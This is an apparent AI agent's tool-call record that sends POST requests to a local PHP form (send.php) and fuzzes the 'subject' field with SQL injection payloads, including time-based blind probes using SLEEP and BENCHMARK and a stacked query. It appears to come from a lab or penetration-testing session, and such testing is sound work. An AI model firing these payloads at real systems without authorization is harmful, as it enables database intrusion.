# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"content-type":"application/x-www-form-urlencoded","form":{"email":"e@t.com","fullname":"a","phone":"1","subject":"{{params(p)}}"},"fuzztag":true,"max-body-size":80,"max-requests":10,"method":"POST","redirect-times":0,"timeout":25,"url":"http://127.0.0.1:33084/send.php","variables":{"p":["s","s'","s')","s'-- -","s\"","s\\","s' AND SLEEP(3)-- -","s'||(SELECT SLEEP(3))||'","s';SELECT SLEEP(3)-- -","s' AND BENCHMARK(5000000,MD5(1))-- -"]}},"identifier":"probe_subject_time_stack"}
```

